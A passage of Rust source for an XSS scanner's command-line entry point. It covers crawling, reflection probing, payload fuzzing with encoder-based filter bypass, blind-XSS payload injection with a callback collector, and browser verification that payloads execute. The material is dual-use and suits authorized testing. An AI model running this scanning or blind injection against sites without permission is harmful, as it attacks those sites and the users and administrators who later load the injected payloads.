//! xssferret — Rust XSS scanner combining:
//!   kxss-style reflection check, context detection, XSStrike/Dalfox-style
//!   payload fuzzing, blind-XSS callback payloads, DOM sink/source grep,
//!   JSON + text reporting.
//!
//! Authorized testing only. See README.

mod ast_dom;
mod blind;
mod domain;
mod context;
mod crawler;
mod dom;
mod waf;
mod payloads;
mod ratelimit;
mod ui;
mod verify;

use anyhow::{Context as _, Result};
use clap::{Parser, Subcommand, ValueEnum};
use context::Context;
use serde::Serialize;
use std::collections::BTreeMap;
use std::time::Duration;
use url::Url;

#[derive(Parser)]
#[command(name = "xssferret", version,
    about = "Rust XSS scanner (authorized testing only)",
    after_help = "Author: Sunjid Ahmed\nGitHub: https://github.com/r00tsunjid")]
struct Cli {
    /// Disable the startup banner
    #[arg(long, global = true)]
    no_banner: bool,
    /// Color output: auto (TTY only, honors NO_COLOR) | always | never
    #[arg(long, global = true, value_enum, default_value_t = ColorArg::Auto)]
    color: ColorArg,
    /// Color theme: neon | ocean | sunset | mono
    #[arg(long, global = true, value_enum, default_value_t = ThemeArg::Neon)]
    theme: ThemeArg,
    #[command(subcommand)]
    cmd: Cmd,
}

#[derive(Clone, Copy, ValueEnum)]
enum ColorArg {
    Auto,
    Always,
    Never,
}

#[derive(Clone, Copy, ValueEnum)]
enum ThemeArg {
    Neon,
    Ocean,
    Sunset,
    Mono,
}

impl From<ThemeArg> for ui::Theme {
    fn from(t: ThemeArg) -> Self {
        match t {
            ThemeArg::Neon => ui::Theme::Neon,
            ThemeArg::Ocean => ui::Theme::Ocean,
            ThemeArg::Sunset => ui::Theme::Sunset,
            ThemeArg::Mono => ui::Theme::Mono,
        }
    }
}

impl From<ColorArg> for ui::ColorChoice {
    fn from(c: ColorArg) -> Self {
        match c {
            ColorArg::Auto => ui::ColorChoice::Auto,
            ColorArg::Always => ui::ColorChoice::Always,
            ColorArg::Never => ui::ColorChoice::Never,
        }
    }
}

#[derive(Subcommand)]
enum Cmd {
    /// Scan one URL (its query parameters), or many from --list / stdin
    Scan(ScanArgs),
    /// Same-origin crawl: links, forms, robots/sitemap seeds, JS endpoints
    Crawl {
        url: String,
        #[arg(long, default_value_t = 40)]
        max_pages: usize,
        #[arg(long)] cookie: Option<String>,
        #[arg(long = "header")] headers: Vec<String>,
        #[arg(long, default_value_t = 10)] timeout: u64,
        /// Render each page in headless Chrome; collect links/forms from post-JS DOM
        #[arg(long)] render: bool,
        /// With rendering: scroll + click safe buttons/links (implies --render)
        #[arg(long)] render_interact: bool,
        /// With rendering: type into search/text fields + fill safe forms (implies --render)
        #[arg(long)] render_type: bool,
        /// Login page URL: fill + submit the login form in Chrome first
        /// (needs --username + --password-env; password read from env only)
        #[arg(long)] login_url: Option<String>,
        #[arg(long)] username: Option<String>,
        /// Name of the env var holding the login password (never a CLI value)
        #[arg(long)] password_env: Option<String>,
        /// Multi-step login JSON file (steps with env-named secrets;
        /// see examples/login-steps.json)
        #[arg(long)] login_steps: Option<String>,
        /// Name of the env var holding the TOTP secret for MFA login
        #[arg(long)] totp_env: Option<String>,
        /// Also fetch cross-origin <script src> files for JS mining
        #[arg(long)] allow_cross_origin_scripts: bool,
        /// Max BFS depth from the start URL
        #[arg(long)] depth: Option<usize>,
        /// Also crawl subdomains of the target host
        #[arg(long)] include_subdomains: bool,
        #[arg(long)] chrome_path: Option<String>,
        /// Max requests/second (token bucket, shared across threads; 0 = unlimited)
        #[arg(long, default_value_t = 0.0)] rate_limit: f64,
        #[arg(long, value_enum, default_value_t = Format::Text)] format: Format,
        #[arg(long)] output: Option<String>,
        /// Save all discovered URLs (one per line, deduped) to this file
        #[arg(long = "urls-out", default_value = "urls.txt")] urls_out: String,
        /// Don't write the discovered-URLs file (overrides --urls-out)
        #[arg(long)] no_urls_out: bool,
        /// Fetch + save URLs only (crawl never scans; accepted for parity with `domain`)
        #[arg(long)] urls_only: bool,
    },
    /// DOM XSS scan: cross-line taint + postMessage; --dynamic = instrumented browser canary
    Dom {
        url: String,
        #[arg(long)] dynamic: bool,
        /// Also fetch cross-origin <script src>/import chunks for taint tracking
        #[arg(long)] allow_cross_origin_scripts: bool,
        #[arg(long)] chrome_path: Option<String>,
        #[arg(long)] cookie: Option<String>,
        #[arg(long = "header")] headers: Vec<String>,
        #[arg(long, default_value_t = 10)] timeout: u64,
        #[arg(long, value_enum, default_value_t = Format::Text)] format: Format,
        #[arg(long)] output: Option<String>,
    },
    /// Generate blind XSS payloads (tokenised, polyglot + DOM-snapshot)
    Blind {
        #[arg(long)] callback: String,
        #[arg(long, default_value = "field")] label: String,
    },
    /// Run the self-hosted blind-XSS callback collector
    Listen {
        #[arg(long, default_value = "0.0.0.0")] host: String,
        #[arg(long, default_value_t = 8000)] port: u16,
        /// POST each hit as JSON to this webhook (Slack/Discord/generic)
        #[arg(long)] webhook: Option<String>,
        /// Expose the collector via a tunnel helper:
        /// auto | cloudflared | ngrok | localtunnel (auto tries each
        /// installed helper in that order; nothing is downloaded)
        #[arg(long)] tunnel: Option<String>,
        /// Also poll an out-of-band interaction source and log/webhook
        /// hits: `interactsh` (spawn installed interactsh-client,
        /// print its payload domain) or an https:// poll endpoint
        /// returning JSON/text entries (deduped across polls)
        #[arg(long = "oob-poll")] oob_poll: Option<String>,
        /// Seconds between --oob-poll HTTP polls
        #[arg(long = "oob-interval", default_value_t = 15)] oob_interval: u64,
        /// Env var holding a bearer token for the --oob-poll endpoint
        #[arg(long = "oob-token-env")] oob_token_env: Option<String>,
    },
    /// One domain in, everything tested: deep crawl + robots/sitemap +
    /// JS mining + common paths + Wayback CDX + parameter discovery,
    /// then scan ALL param'd URLs + forms + DOM
    Domain(DomainArgs),
    /// Crawl, then scan every discovered param'd URL + DOM scan
    Full {
        url: String,
        #[arg(long, default_value_t = 40)] max_pages: usize,
        #[arg(long, default_value_t = 15)] max_scan_targets: usize,
        #[command(flatten)] scan: ScanArgs,
    },
    /// Print generated payloads without sending anything
    Payloads {
        /// html | attribute_double | attribute_single | attribute_unquoted | script | comment | url_attribute
        #[arg(long, default_value = "html")]
        context: String,
        /// Blind callback URL, e.g. https://your-id.xss.ht
        #[arg(long)]
        blind: Option<String>,
        /// Manual payload to craft/print (repeatable; {marker}/{callback} expand)
        #[arg(long = "payload")] payload: Vec<String>,
        /// File with one manual payload per line (repeatable)
        #[arg(long = "payload-file")] payload_file: Vec<String>,
        /// Payload template with {marker}/{callback} placeholders (repeatable)
        #[arg(long = "payload-template")] payload_template: Vec<String>,
        /// Encode variants: entity|url|double-url|unicode|case|hex (repeatable)
        #[arg(long = "encode")] encode: Vec<String>,
        /// Craft variants for this tag (svg, img, script, details, a, iframe, ...)
        #[arg(long)] tag: Option<String>,
        /// Event handler for crafted variants (default: per-tag, e.g. svg=onload)
        #[arg(long)] event: Option<String>,
        /// Extra attribute inserted verbatim, e.g. --attr "src=x" / --attr autofocus
        #[arg(long)] attr: Option<String>,
        /// Handler JS body for crafted variants
        #[arg(long, default_value = "alert(1)")] js: String,
    },
}

#[derive(Clone, ValueEnum)]
enum Format {
    Text,
    Json,
    Html,
}

#[derive(clap::Args, Clone)]
struct ScanArgs {
    /// Target URL with query params, e.g. "https://target/search?q=test"
    url: Option<String>,
    /// File with one URL per line (or "-" for stdin)
    #[arg(long)]
    list: Option<String>,
    /// Only test this parameter (default: every query parameter)
    #[arg(long)]
    param: Option<String>,
    /// Blind XSS callback URL (payloads are generated; add --blind-inject to send them)
    #[arg(long)]
    blind: Option<String>,
    /// Actually inject blind payloads (they fire later, e.g. in an admin panel)
    #[arg(long)]
    blind_inject: bool,
    /// Manual payload, tried BEFORE built-ins (repeatable; {marker}/{callback} expand)
    #[arg(long = "payload")]
    payload: Vec<String>,
    /// File with one manual payload per line, tried before built-ins (repeatable)
    #[arg(long = "payload-file")]
    payload_file: Vec<String>,
    /// Payload template with {marker}/{callback} placeholders (repeatable)
    #[arg(long = "payload-template")]
    payload_template: Vec<String>,
    /// Resolved manual payloads (not a CLI flag)
    #[arg(skip)]
    custom_payloads: Vec<String>,
    /// Skip payload fuzzing, reflection + DOM grep only (fast triage)
    #[arg(long)]
    reflect_only: bool,
    /// Verify reflected_unencoded findings in headless Chrome: load the
    /// payload URL and check the alert actually executes (verified=true/false).
    /// ON by default for `domain` (accuracy: unverified != confirmed);
    /// opt-in for scan/full. Use --no-verify to disable.
    #[arg(long)]
    verify: bool,
    /// Disable headless-Chrome verification (domain verifies by default)
    #[arg(long)]
    no_verify: bool,
    /// Keep duplicate findings (default: dedupe same host+path+param+status,
    /// keeping the highest-confidence occurrence and counting the rest)
    #[arg(long)]
    no_dedupe: bool,
    /// Path to Chrome/Chromium binary for --verify
    /// (default: $CHROME_PATH / $CHROME, then common install paths / PATH)
    #[arg(long)]
    chrome_path: Option<String>,
    /// Per-finding browser verification timeout in seconds
    #[arg(long, default_value_t = 15)]
    verify_timeout: u64,
    /// Cookie header value
    #[arg(long)]
    cookie: Option<String>,
    /// Extra header "Name: value" (repeatable)
    #[arg(long = "header")]
    headers: Vec<String>,
    /// Per-request timeout in seconds
    #[arg(long, default_value_t = 10)]
    timeout: u64,
    /// Delay between requests in ms (be polite / avoid rate limits)
    #[arg(long, default_value_t = 0)]
    delay: u64,
    /// Test params as POST form fields instead of GET query string
    #[arg(long)] post: bool,
    /// With --post, send JSON body instead of form encoding
    #[arg(long)] json: bool,
    /// True kxss per-char probe: classify each meta-char raw/entity/url/stripped
    #[arg(long)] per_char: bool,
    /// Also check User-Agent/Referer/X-Forwarded-For reflection
    #[arg(long)] scan_headers: bool,
    /// Rotate payload encoders (entity/url/case/unicode/double-url/null) if raw fails
    #[arg(long)] encoders: bool,
    /// Dynamic DOM scan in headless Chrome (instrumented sinks + canary)
    #[arg(long)] dynamic_dom: bool,
    /// Concurrent target scans (for --list)
    #[arg(long, default_value_t = 1)] threads: usize,
    /// Max requests/second across all threads (token bucket; 0 = unlimited).
    /// Chrome subresources count too (CDP Fetch interception).
    #[arg(long, default_value_t = 0.0)] rate_limit: f64,
    /// Stored-XSS second-order check: inject marker+payload, then re-fetch
    /// the same URL and any --stored-url listing pages looking for it
    #[arg(long)] stored: bool,
    /// Extra listing page to re-fetch for --stored (repeatable)
    #[arg(long = "stored-url")] stored_urls: Vec<String>,
    /// Seconds to wait after injecting before re-fetching (--stored)
    #[arg(long, default_value_t = 0)] stored_wait: u64,
    /// Extra host to re-check for --stored, e.g. admin.example.com
    /// (root + listing/admin paths on that host; repeatable)
    #[arg(long = "stored-host")] stored_hosts: Vec<String>,
    /// Re-check EVERY discovered/sitemap page for --stored, not just
    /// listing/admin-looking ones (sitemap-wide; more requests)
    #[arg(long)] stored_all_pages: bool,
    /// Also fetch cross-origin <script src>/import chunks for DOM
    /// taint tracking (off by default: no silent third-party fetches)
    #[arg(long)] allow_cross_origin_scripts: bool,
    /// (full) Render crawled pages in headless Chrome for post-JS links/forms
    #[arg(long)] render: bool,
    /// (full/domain) Scroll + click safe buttons/links while rendering
    #[arg(long)] render_interact: bool,
    /// (full/domain/crawl) Type into search/text fields + fill safe
    /// forms while rendering (implies --render)
    #[arg(long)] render_type: bool,
    /// Login page URL: fill + submit the login form in Chrome first
    /// (needs --username + --password-env; password read from env only)
    #[arg(long)] login_url: Option<String>,
    #[arg(long)] username: Option<String>,
    /// Name of the env var holding the login password (never a CLI value)
    #[arg(long)] password_env: Option<String>,
    /// Multi-step login JSON file (steps with env-named secrets;
    /// see examples/login-steps.json)
    #[arg(long)] login_steps: Option<String>,
    /// Name of the env var holding the TOTP secret for MFA login
    /// (base32 or otpauth:// URL; code filled after the password step)
    #[arg(long)] totp_env: Option<String>,
    /// Resolved login config (not a CLI flag; secrets from env)
    #[arg(skip)]
    login_config: Option<verify::LoginConfig>,
    /// Print per-target progress to stderr (domain/full)
    #[arg(skip)]
    progress: bool,
    /// Shared token bucket built from --rate-limit (not a CLI flag)
    #[arg(skip)]
    rate_limiter: Option<std::sync::Arc<ratelimit::RateLimiter>>,
    #[arg(long, value_enum, default_value_t = Format::Text)]
    format: Format,
    /// Write report to this file instead of stdout
    #[arg(long)]
    output: Option<String>,
}

#[derive(clap::Args, Clone)]
struct DomainArgs {
    /// Target domain or URL, e.g. example.com or https://example.com/app
    target: String,
    /// Max pages to crawl
    #[arg(long, default_value_t = 200)] max_pages: usize,
    /// Max BFS crawl depth
    #[arg(long, default_value_t = 5)] depth: usize,
    /// Concurrent target scans
    #[arg(long, default_value_t = 5)] threads: usize,
    /// Max requests/second (token bucket incl. Chrome loads; 0 = unlimited)
    #[arg(long, default_value_t = 0.0)] rate_limit: f64,
    /// Render pages in headless Chrome (post-JS links/forms)
    #[arg(long)] render: bool,
    /// Scroll + click safe buttons/links while rendering (implies --render)
    #[arg(long)] render_interact: bool,
    /// Type into search/text fields + fill safe forms while rendering
    /// (implies --render)
    #[arg(long)] render_type: bool,
    /// Login page URL: fill + submit the login form in Chrome first
    /// (needs --username + --password-env; password read from env only)
    #[arg(long)] login_url: Option<String>,
    #[arg(long)] username: Option<String>,
    /// Name of the env var holding the login password (never a CLI value)
    #[arg(long)] password_env: Option<String>,
    /// Multi-step login JSON file (steps with env-named secrets)
    #[arg(long)] login_steps: Option<String>,
    /// Name of the env var holding the TOTP secret for MFA login
    #[arg(long)] totp_env: Option<String>,
    /// Verify findings in headless Chrome (payload must execute).
    /// Default ON for domain when Chrome is available; --no-verify disables.
    #[arg(long)] verify: bool,
    /// Disable default headless-Chrome verification for domain
    #[arg(long)] no_verify: bool,
    /// Keep duplicate findings (default: dedupe, count occurrences)
    #[arg(long)] no_dedupe: bool,
    #[arg(long, value_enum, default_value_t = Format::Text)] format: Format,
    #[arg(long)] output: Option<String>,
    /// Also crawl/test subdomains of the target
    #[arg(long)] include_subdomains: bool,
    #[arg(long)] cookie: Option<String>,
    #[arg(long = "header")] headers: Vec<String>,
    #[arg(long, default_value_t = 10)] timeout: u64,
    #[arg(long)] chrome_path: Option<String>,
    /// Stored-XSS check with listing/admin pages auto-discovered from the crawl
    #[arg(long)] stored: bool,
    /// Extra host to re-check for --stored (repeatable), e.g. admin.example.com
    #[arg(long = "stored-host")] stored_hosts: Vec<String>,
    /// Re-check EVERY discovered/sitemap page for --stored
    #[arg(long)] stored_all_pages: bool,
    /// Also fetch cross-origin <script src>/import chunks for DOM taint
    #[arg(long)] allow_cross_origin_scripts: bool,
    /// Skip the live pre-check that drops dead Wayback URLs
    #[arg(long)] no_wayback_check: bool,
    /// Max archived URLs to live-check (param'd first; rest kept
    /// unchecked). Default 0 = check ALL archived URLs.
    #[arg(long, default_value_t = 0)] wayback_check_limit: usize,
    /// Live-check ALL archived URLs, however many (the default;
    /// overrides --wayback-check-limit)
    #[arg(long)] wayback_check_all: bool,
    /// Concurrent live-check requests for Wayback URLs
    #[arg(long, default_value_t = 20)] wayback_check_concurrency: usize,
    /// Per-char survival classification on every finding (slower)
    #[arg(long)] per_char: bool,
    /// Encoder-bypass rotation when raw payloads are filtered
    #[arg(long)] encoders: bool,
    /// Dynamic DOM canary scan per target (needs Chrome, slower)
    #[arg(long)] dynamic_dom: bool,
    /// Skip Wayback CDX archive URL fetching
    #[arg(long)] no_wayback: bool,
    /// Skip built-in common-path probing
    #[arg(long)] no_common_paths: bool,
    /// Skip parameter discovery on discovered paths
    #[arg(long)] no_param_discovery: bool,
    /// Cap on scan targets (0 = no cap, test everything found)
    #[arg(long, default_value_t = 0)] max_scan_targets: usize,
    /// Save all discovered URLs (one per line, deduped) to this file,
    /// written after discovery and before scanning starts
    #[arg(long = "urls-out", default_value = "urls.txt")] urls_out: String,
    /// Don't write the discovered-URLs file (overrides --urls-out)
    #[arg(long)] no_urls_out: bool,
    /// Only fetch + save URLs (--urls-out); skip parameter discovery and all scanning
    #[arg(long)] urls_only: bool,
    /// Manual payload, tried BEFORE built-ins (repeatable; {marker}/{callback} expand)
    #[arg(long = "payload")] payload: Vec<String>,
    /// File with one manual payload per line, tried before built-ins (repeatable)
    #[arg(long = "payload-file")] payload_file: Vec<String>,
    /// Payload template with {marker}/{callback} placeholders (repeatable)
    #[arg(long = "payload-template")] payload_template: Vec<String>,
    /// Blind callback URL (expands {callback} in manual payloads/templates)
    #[arg(long)] blind: Option<String>,
}

#[derive(Serialize, Default)]
struct Finding {
    url: String,
    parameter: String,
    context: String,
    surviving_chars: String,
    payload: Option<String>,
    /// reflected_unencoded | reflection_only | blind_injected
    status: String,
    snippet: String,
    /// Full URL with the confirmed payload injected (reflected_unencoded only)
    payload_url: Option<String>,
    /// Headless-browser verification: true = payload executed,
    /// false = loaded but did not execute, null = not verified / skipped
    verified: Option<bool>,
    verify_note: Option<String>,
    /// Every context the marker landed in (priority order)
    contexts: Vec<String>,
    /// Encoder that confirmed the payload (none/html_entity_numeric/...)
    encoder: Option<String>,
    /// custom (--payload/--payload-file/--payload-template) | builtin
    #[serde(default, skip_serializing_if = "Option::is_none")]
    payload_source: Option<String>,
    /// Per-char survival classification (--per-char)
    char_status: BTreeMap<String, String>,
    likely_exploitable: bool,
    /// 0-100 confidence this is real, executable XSS (see
    /// confidence_reasons). Verified execution = 100; verified
    /// non-execution caps at 10; inert/non-HTML/blocked reflections
    /// score low and are NOT counted as confirmed.
    #[serde(default)]
    confidence: u8,
    /// high (>=80) | medium (50-79) | low (<50)
    #[serde(default)]
    confidence_level: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    confidence_reasons: Vec<String>,
    /// raw | entity_encoded | url_encoded | double_url_encoded |
    /// js_unicode | case_mangled | not_reflected
    #[serde(default, skip_serializing_if = "Option::is_none")]
    reflection_encoding: Option<String>,
    /// Precise landing spot of the confirmed/inert payload
    /// (html, attribute_double, script_string, textarea, ...)
    #[serde(default, skip_serializing_if = "Option::is_none")]
    landing_context: Option<String>,
    /// How many duplicate occurrences were deduped into this finding
    #[serde(default = "one_usize", skip_serializing_if = "is_one")]
    occurrences: usize,
}

#[allow(dead_code)]
fn one_usize() -> usize { 1 }
fn is_one(n: &usize) -> bool { *n <= 1 }

fn confidence_level(score: u8) -> String {
    if score >= 80 { "high" } else if score >= 50 { "medium" } else { "low" }.into()
}

impl Finding {
    fn set_confidence(&mut self, score: u8, reason: impl Into<String>) {
        self.confidence = score.min(100);
        self.confidence_level = confidence_level(self.confidence);
        let r = reason.into();
        if !r.is_empty() && !self.confidence_reasons.contains(&r) {
            self.confidence_reasons.push(r);
        }
    }
    fn is_confirmed_status(&self) -> bool {
        (self.status == "reflected_unencoded" || self.status == "stored_unencoded")
            && self.verified != Some(false)
    }
}

#[derive(Serialize, Default, Clone)]
struct HeaderReflection {
    header: String,
    /// True only if probe meta-chars survived raw in an executable
    /// landing (a bare alphanumeric marker reflecting is not enough:
    /// it survives HTML-encoding too).
    reflected_directly: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    landing_context: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    reflection_encoding: Option<String>,
}

#[derive(Serialize, Default)]
struct UrlReport {
    url: String,
    status_code: Option<u16>,
    findings: Vec<Finding>,
    dom_hits: Vec<dom::DomHit>,
    blind_payloads: Vec<String>,
    error: Option<String>,
    waf_hint: Option<String>,
    dom_findings: Vec<dom::DomFinding>,
    header_reflections: Vec<HeaderReflection>,
    dom_dynamic_hits: Vec<verify::DomDynamicHit>,
}

#[derive(Serialize)]
struct Report {
    tool: &'static str,
    version: &'static str,
    targets: Vec<UrlReport>,
    summary: BTreeMap<String, usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    crawl: Option<crawler::CrawlReport>,
    #[serde(skip_serializing_if = "Option::is_none")]
    domain: Option<domain::DomainReport>,
    remediation: BTreeMap<String, String>,
}

fn remediation() -> BTreeMap<String, String> {
    [
        ("reflection", "Context-aware output encoding (HTML-entity for body/attributes, JS-string escape for script contexts) plus a strict Content-Security-Policy. Never rely on a blocklist alone."),
        ("dom", "Avoid innerHTML/document.write/eval with values from location, postMessage or document.referrer. Use textContent/createElement, or DOMPurify if HTML rendering is required."),
        ("postmessage", "Validate event.origin against an explicit allow-list before trusting event.data; never use '*' as targetOrigin."),
        ("stored", "Encode on output everywhere the stored value is rendered (listing, detail, admin views); sanitize rich text with DOMPurify server-side too. Stored payloads fire for every viewer, not just the submitter."),
        ("blind", "Encode on output wherever the value is later rendered (admin panels, log viewers) -- no immediate response does not mean safe downstream."),
    ].iter().map(|(k, v)| (k.to_string(), v.to_string())).collect()
}

fn set_param(base: &Url, name: &str, value: &str) -> Url {
    let mut u = base.clone();
    let pairs: Vec<(String, String)> = base
        .query_pairs()
        .map(|(k, v)| {
            if k == name {
                (k.into_owned(), value.to_string())
            } else {
                (k.into_owned(), v.into_owned())
            }
        })
        .collect();
    u.query_pairs_mut().clear().extend_pairs(pairs);
    u
}

struct Resp { code: u16, body: String, headers: Vec<(String, String)> }

impl Resp {
    fn header(&self, name: &str) -> Option<&str> {
        self.headers.iter()
            .find(|(k, _)| k.eq_ignore_ascii_case(name))
            .map(|(_, v)| v.as_str())
    }
    fn content_type(&self) -> String {
        self.header("content-type").unwrap_or("").to_ascii_lowercase()
    }
    /// Only HTML documents execute reflected markup directly. JSON /
    /// text / XML / JS responses reflecting a payload verbatim are a
    /// classic scanner false positive (may still matter if consumed
    /// unsafely downstream -- reported, but not as confirmed XSS).
    /// Missing content-type is treated as HTML (browser sniffing).
    fn is_html(&self) -> bool {
        let ct = self.content_type();
        let ct = ct.split(';').next().unwrap_or("").trim();
        if ct.is_empty() { return true; }
        if self.header("content-disposition")
            .map_or(false, |v| v.to_ascii_lowercase().contains("attachment")) {
            return false;
        }
        matches!(ct, "text/html" | "application/xhtml+xml")
    }
    /// CSP that blocks inline script/event handlers: reflection is
    /// real but execution is (currently) prevented -> lower score.
    fn csp_blocks_inline(&self) -> bool {
        let Some(csp) = self.header("content-security-policy") else { return false };
        let csp = csp.to_ascii_lowercase();
        for directive in ["script-src", "default-src"] {
            for part in csp.split(';') {
                let part = part.trim();
                if part.starts_with(directive) {
                    return !part.contains("'unsafe-inline'")
                        && !part.contains("'unsafe-eval'");
                }
            }
        }
        false
    }
    fn is_block_status(&self) -> bool {
        matches!(self.code, 401 | 403 | 406 | 429 | 503)
    }
}

async fn fetch(
    client: &reqwest::Client,
    url: &Url,
    args: &ScanArgs,
) -> Result<Resp> {
    fetch_extra(client, url, args, &[]).await
}

async fn fetch_extra(
    client: &reqwest::Client,
    url: &Url,
    args: &ScanArgs,
    extra: &[(String, String)],
) -> Result<Resp> {
    if let Some(rl) = &args.rate_limiter { rl.wait().await; }
    let mut req = client.get(url.clone());
    if let Some(c) = &args.cookie { req = req.header("Cookie", c); }
    for h in &args.headers {
        if let Some((k, v)) = h.split_once(':') { req = req.header(k.trim(), v.trim()); }
    }
    for (k, v) in extra { req = req.header(k, v); }
    let resp = req.send().await.context("request failed")?;
    let code = resp.status().as_u16();
    let headers = resp.headers().iter()
        .map(|(k, v)| (k.to_string(), v.to_str().unwrap_or("").to_string())).collect();
    let body = resp.text().await.unwrap_or_default();
    if args.delay > 0 { tokio::time::sleep(Duration::from_millis(args.delay)).await; }
    Ok(Resp { code, body, headers })
}

fn pct(s: &str) -> String {
    s.bytes().map(|b| match b {
        b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => (b as char).to_string(),
        _ => format!("%{b:02X}"),
    }).collect()
}

/// Send one injected value: GET query, POST form, or POST JSON (--post/--json).
async fn send_value(
    client: &reqwest::Client, base: &Url, param: &str, value: &str, args: &ScanArgs,
) -> Result<Resp> {
    if !args.post {
        return fetch(client, &set_param(base, param, value), args).await;
    }
    let mut pairs: Vec<(String, String)> = base.query_pairs()
        .map(|(k, v)| (k.into_owned(), v.into_owned())).collect();
    if let Some(p) = pairs.iter_mut().find(|(k, _)| k == param) {
        p.1 = value.to_string();
    } else {
        pairs.push((param.to_string(), value.to_string()));
    }
    if let Some(rl) = &args.rate_limiter { rl.wait().await; }
    let mut req = client.post(base.clone());
    if let Some(c) = &args.cookie { req = req.header("Cookie", c); }
    for h in &args.headers {
        if let Some((k, v)) = h.split_once(':') { req = req.header(k.trim(), v.trim()); }
    }
    req = if args.json {
        let obj: serde_json::Map<String, serde_json::Value> = pairs.into_iter()
            .map(|(k, v)| (k, serde_json::Value::String(v))).collect();
        req.header("Content-Type", "application/json")
            .body(serde_json::Value::Object(obj).to_string())
    } else {
        req.header("Content-Type", "application/x-www-form-urlencoded")
            .body(pairs.iter().map(|(k, v)| format!("{}={}", pct(k), pct(v))).collect::<Vec<_>>().join("&"))
    };
    let resp = req.send().await.context("request failed")?;
    let code = resp.status().as_u16();
    let headers = resp.headers().iter()
        .map(|(k, v)| (k.to_string(), v.to_str().unwrap_or("").to_string())).collect();
    let body = resp.text().await.unwrap_or_default();
    if args.delay > 0 { tokio::time::sleep(Duration::from_millis(args.delay)).await; }
    Ok(Resp { code, body, headers })
}

/// True kxss per-char survival classification.
async fn probe_char_status(
    client: &reqwest::Client, base: &Url, param: &str, args: &ScanArgs,
) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    for ch in payloads::PROBE_CHARS {
        let (m1, m2) = (payloads::random_marker(6), payloads::random_marker(6));
        let value = format!("{m1}{ch}{m2}");
        let status = match send_value(client, base, param, &value, args).await {
            Ok(r) => {
                if !r.body.contains(&m1) || !r.body.contains(&m2) {
                    "param_not_reflected".to_string()
                } else if let Some(start) = r.body.find(&m1).map(|i| i + m1.len()) {
                    match r.body[start..].find(&m2) {
                        Some(end) => {
                            let landed = &r.body[start..start + end];
                            if landed == ch.to_string() { "raw".into() }
                            else if landed.is_empty() { "stripped".into() }
                            else if landed.starts_with('&') && landed.ends_with(';') { "entity_encoded".into() }
                            else if landed.contains('%') { "url_encoded".into() }
                            else { format!("transformed:{landed}") }
                        }
                        None => "ambiguous".into(),
                    }
                } else { "ambiguous".into() }
            }
            Err(e) => format!("error:{e}"),
        };
        out.insert(ch.to_string(), status);
    }
    out
}

/// Resolve manual payloads from --payload / --payload-file /
/// --payload-template, expanding {marker} and {callback}.
fn resolve_custom_payloads(raw: &[String], files: &[String], templates: &[String],
                           callback: Option<&str>) -> Result<Vec<String>> {
    let mut all: Vec<String> = Vec::new();
    all.extend(raw.iter().cloned());
    for f in files {
        let text = std::fs::read_to_string(f)
            .with_context(|| format!("reading --payload-file {f}"))?;
        all.extend(text.lines().map(|l| l.trim().to_string())
            .filter(|l| !l.is_empty() && !l.starts_with('#')));
    }
    all.extend(templates.iter().cloned());
    let mut out = Vec::new();
    for p in all {
        let expanded = payloads::expand_template(p.trim(), callback);
        if expanded.contains("{callback}") {
            anyhow::bail!("payload uses {{callback}} but no callback URL given \
                (scan/domain/payloads: pass --blind <url>): {p}");
        }
        out.push(expanded);
    }
    Ok(dedupe_exact(out))
}

/// Resolve login flags. Secrets come from named environment
/// variables ONLY -- never CLI arguments (shell history / process
/// list) and never printed. Three shapes:
///   * classic: --login-url + --username + --password-env
///   * classic + MFA: ... + --totp-env <ENV with base32 secret>
///   * multi-step: --login-steps <JSON file> (see examples/login-steps.json)
fn resolve_login(login_url: &Option<String>, username: &Option<String>,
                 password_env: &Option<String>, login_steps: &Option<String>,
                 totp_env: &Option<String>)
    -> Result<Option<verify::LoginConfig>> {
    let env_secret = |name: &str, flag: &str| -> Result<String> {
        let v = std::env::var(name).map_err(|_| anyhow::anyhow!(
            "{flag} {name}: environment variable is not set \
             (export {name}='...' first; secrets are never taken from the CLI)"))?;
        if v.is_empty() {
            anyhow::bail!("{flag} {name}: environment variable is empty");
        }
        Ok(v)
    };
    let totp_secret = match totp_env {
        Some(name) => {
            let secret = env_secret(name, "--totp-env")?;
            // validate now so a bad secret fails fast, not mid-login
            verify::decode_totp_secret(&secret)
                .map_err(|e| anyhow::anyhow!("--totp-env {name}: {e}"))?;
            Some(secret)
        }
        None => None,
    };
    if let Some(path) = login_steps {
        let text = std::fs::read_to_string(path)
            .with_context(|| format!("reading --login-steps {path}"))?;
        let steps = verify::parse_login_steps(&text).map_err(anyhow::Error::msg)?;
        return Ok(Some(verify::LoginConfig {
            url: login_url.clone().unwrap_or_default(),
            username: username.clone().unwrap_or_default(),
            password: String::new(),
            steps,
            totp_secret,
        }));
    }
    match (login_url, username, password_env) {
        (None, None, None) => {
            if totp_secret.is_some() {
                anyhow::bail!(
                    "--totp-env needs a login: add --login-url/--username/--password-env \
                     or --login-steps");
            }
            Ok(None)
        }
        (Some(url), Some(user), Some(env_name)) => Ok(Some(verify::LoginConfig {
            url: url.clone(),
            username: user.clone(),
            password: env_secret(env_name, "--password-env")?,
            steps: Vec::new(),
            totp_secret,
        })),
        _ => anyhow::bail!(
            "login needs all three: --login-url <url> --username <user> \
             --password-env <ENV_VAR_NAME> (or --login-steps <file>)"),
    }
}

async fn scan_url(client: &reqwest::Client, raw: &str, args: &ScanArgs) -> UrlReport {
    let mut rep = UrlReport {
        url: raw.to_string(),
        ..Default::default()
    };
    let base = match Url::parse(raw) {
        Ok(u) => u,
        Err(e) => {
            rep.error = Some(format!("bad URL: {e}"));
            return rep;
        }
    };
    if let Some(cb) = &args.blind {
        rep.blind_payloads = payloads::blind(cb);
    }

    // Baseline fetch for DOM sink/source grep + differential
    // accuracy checks (static payload occurrences, content-type).
    let mut baseline_body = String::new();
    match fetch(client, &base, args).await {
        Ok(r) => {
            baseline_body = r.body.clone();
            rep.status_code = Some(r.code);
            rep.waf_hint = waf::detect(&r.headers, &r.body, r.code);
            rep.dom_hits = dom::grep(&r.body);
            // Cross-file DOM taint: inline + external same-origin scripts
            // analysed together (helper in lib.js, sink in app.js, ...)
            let mut scripts: Vec<(String, String)> = Vec::new();
            let mut fetched = 0;
            for (origin, code, src) in dom::extract_scripts(&r.body) {
